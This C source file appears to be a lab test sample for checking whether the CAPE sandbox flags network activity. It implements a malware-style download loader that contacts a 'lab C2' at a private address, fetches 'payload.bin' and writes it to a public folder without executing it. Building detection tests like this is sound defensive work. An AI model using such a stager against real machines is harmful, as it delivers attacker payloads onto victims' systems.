// AUDIT LOADER B: HTTP download loader (WinINet) — payload staged from lab C2.
// Purpose: exercise CAPE network scoring with a SUCCESSFUL connection
// (the snapshot lacks the in-guest mock C2, so we beacon the host instead).
// Compile: x86_64-w64-mingw32-gcc -O2 -o build/loader_http_download.exe loader_http_download.c -lwininet
#include <windows.h>
#include <wininet.h>
#include <stdio.h>
#include <stdlib.h>

#define C2_URL      "http://192.168.183.1:8002/dl/payload.bin"
#define STAGE_PATH  "C:\\Users\\Public\\payload.bin"

int main(void) {
    HINTERNET hInet = NULL, hUrl = NULL;
    DWORD bytesRead = 0, total = 0;
    int ret = EXIT_FAILURE;

    hInet = InternetOpenA("C1Loader/1.0", INTERNET_OPEN_TYPE_PRECONFIG,
                          NULL, NULL, 0);
    if (!hInet) {
        fprintf(stderr, "[loaderB] InternetOpen failed: %lu\n", GetLastError());
        goto cleanup;
    }

    hUrl = InternetOpenUrlA(hInet, C2_URL, NULL, 0,
                            INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hUrl) {
        fprintf(stderr, "[loaderB] InternetOpenUrl failed: %lu\n", GetLastError());
        goto cleanup;
    }

    HANDLE hFile = CreateFileA(STAGE_PATH, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[loaderB] CreateFile stage failed: %lu\n", GetLastError());
        goto cleanup;
    }

    char buf[4096];
    while (InternetReadFile(hUrl, buf, sizeof(buf), &bytesRead) && bytesRead > 0) {
        DWORD written = 0;
        WriteFile(hFile, buf, bytesRead, &written, NULL);
        total += bytesRead;
    }
    CloseHandle(hFile);

    printf("[loaderB] downloaded %lu bytes from %s -> %s\n", total, C2_URL, STAGE_PATH);
    ret = EXIT_SUCCESS;

cleanup:
    if (hUrl) InternetCloseHandle(hUrl);
    if (hInet) InternetCloseHandle(hInet);
    return ret;
}
